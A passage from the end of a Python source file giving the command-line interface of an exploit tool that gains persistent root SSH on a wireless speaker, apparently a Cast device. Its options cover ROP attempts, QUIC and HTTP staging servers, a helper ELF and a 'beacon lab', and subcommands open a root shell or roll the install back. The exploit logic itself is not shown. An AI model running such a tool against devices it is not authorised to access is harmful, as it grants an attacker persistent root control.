                        help='Rollback our SSH install (removes only our hook line and stops our sshd) then exit.')

    p = argparse.ArgumentParser(description='L05G wireless root SSH tool (key-only Dropbear on port 2222).')
    sub = p.add_subparsers(dest='subcmd')

    pr = sub.add_parser('root', parents=[common], help='Obtain persistent root SSH (default command).')
    pr.add_argument('--force', action='store_true', help='Run exploit even if root SSH already works.')
    pr.add_argument('--attempts', '--retries', dest='attempts', type=int, default=4, help='Max full exploit attempts (default: 4).')
    pr.add_argument('--root-timeout', dest='root_timeout', type=float, default=90.0,
                    help='Seconds to wait for root SSH after ROP per attempt (default: 90).')
    pr.add_argument('--quic-port', dest='quic_port', type=int, default=0, help='UDP QUIC server port (default: 0 = auto free port).')
    pr.add_argument('--http-port', dest='http_port', type=int, default=0, help='TCP HTTP port for UL OOB + helper.elf (default: 0 = auto free port).')
    pr.add_argument('--lab-port', dest='lab_port', type=int, default=0, help='TCP HTTP port for page/cmd/beacon lab (default: 0 = auto free port).')
    pr.add_argument('--allow-untested-build', dest='allow_untested_build', action='store_true',
                    help='Allow running on a cast_build_revision other than 1.52.272222 (at your own risk).')
    pr.add_argument('--skip-preflight', dest='skip_preflight', action='store_true', help='Skip fetching eureka_info preflight.')
    pr.add_argument('--cross-gcc', dest='cross_gcc', default=None, help='Explicit ARM cross-gcc path (default: auto-detect).')
    pr.add_argument('--helper-path', dest='helper_path', default=None, help='Use prebuilt helper ELF instead of compiling helper.c.')

    sub.add_parser('verify', parents=[common], help='Verify root SSH, key-only auth, persistence (read-only except temp md5 files cleaned inline).')

    ps = sub.add_parser('shell', parents=[common], help='Run root shell or command over SSH.')
    ps.add_argument('cmd', nargs=argparse.REMAINDER, help='Optional remote command (e.g. shell --target-ip X -- id)')

    pu = sub.add_parser('uninstall', parents=[common], help='Rollback our SSH install (requires --yes).')
    pu.add_argument('--yes', action='store_true', help='Confirm rollback.')

    pp = sub.add_parser('prepare-stage', parents=[common], help='Build local stage and helper ELF without touching speaker.')
    pp.add_argument('--cross-gcc', dest='cross_gcc', default=None, help='Explicit ARM cross-gcc path.')
    pp.add_argument('--helper-path', dest='helper_path', default=None, help='Use prebuilt helper ELF instead of compiling helper.c.')
    return p


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if argv and argv[0] in ('-h', '--help'):
        build_parser().print_help()
        return 0
    if '--rollback' in argv and not argv[0] in ('root', 'verify', 'shell', 'uninstall', 'prepare-stage'):
        argv = ['root'] + argv
    elif not argv or argv[0].startswith('-'):
        if argv and argv[0].startswith('-') and argv[0] not in ('--rollback',):
            argv = ['root'] + argv
        elif not argv:
            build_parser().print_help()
            return 2

    args = build_parser().parse_args(argv)
    # Require --target-ip for all non-help invocations (keeps CLI explicit, no default private IP).
    if not getattr(args, 'target_ip', None):
        print('error: --target-ip <IP> is required (no default speaker IP is assumed).', file=sys.stderr)
        return 2
    args.state_dir = str(Path(args.state_dir).expanduser().resolve())

    if args.subcmd == 'verify':
        ok = cmd_verify(args)
        return 0 if ok else 1
    elif args.subcmd == 'shell':
        return cmd_shell(args)
    elif args.subcmd == 'uninstall':
        return cmd_uninstall(args)
    elif args.subcmd == 'prepare-stage':
        return cmd_prepare_stage(args)
    else:
        return cmd_root(args)


if __name__ == '__main__':
    sys.exit(main())
